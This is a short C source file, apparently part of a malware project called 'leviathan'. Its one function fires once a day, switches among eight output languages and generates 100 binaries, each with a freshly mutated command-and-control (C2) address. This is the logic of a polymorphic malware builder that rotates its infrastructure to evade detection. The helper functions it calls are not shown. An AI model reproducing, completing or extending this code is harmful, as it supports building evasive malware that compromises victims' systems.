#include "../../include/leviathan.h"
void dod_daily_rotation(void){static int current_lang=0;static u64 last=0;u64 now=GetTickCount64();if(now-last>86400000){current_lang=(current_lang+1)%8;last=now;for(int i=0;i<100;i++){char c2[64];dod_mutate_c2_address(c2);dod_generate_binary(current_lang,c2);}}}
